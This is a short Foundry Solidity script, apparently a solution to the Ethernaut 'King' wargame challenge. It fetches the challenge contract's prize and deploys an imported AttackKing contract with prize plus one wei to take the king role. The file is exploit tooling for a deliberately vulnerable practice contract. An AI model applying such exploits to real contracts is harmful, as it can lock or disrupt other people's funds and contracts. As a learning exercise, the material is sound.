//SPDX-License-Identifier: MIT

pragma solidity ^0.8.0;

import "forge-std/Script.sol";
import "../../src/King/King.sol";
import "../../src/King/AttackKing.sol";

contract DeployAttackKing is Script {
    function run() public {
        //replace with your instance address
        address payable kingAddress = payable(
            0x436f888f6867eE42e4a2AF7189B829Be221A995F
        );

        King king = King(kingAddress);

        uint256 prize = king.prize();

        vm.startBroadcast();

        //prize +1 make sure your AttackKing contract to be the new king
        new AttackKing{value: prize + 1}(payable(kingAddress));

        vm.stopBroadcast();
    }
}
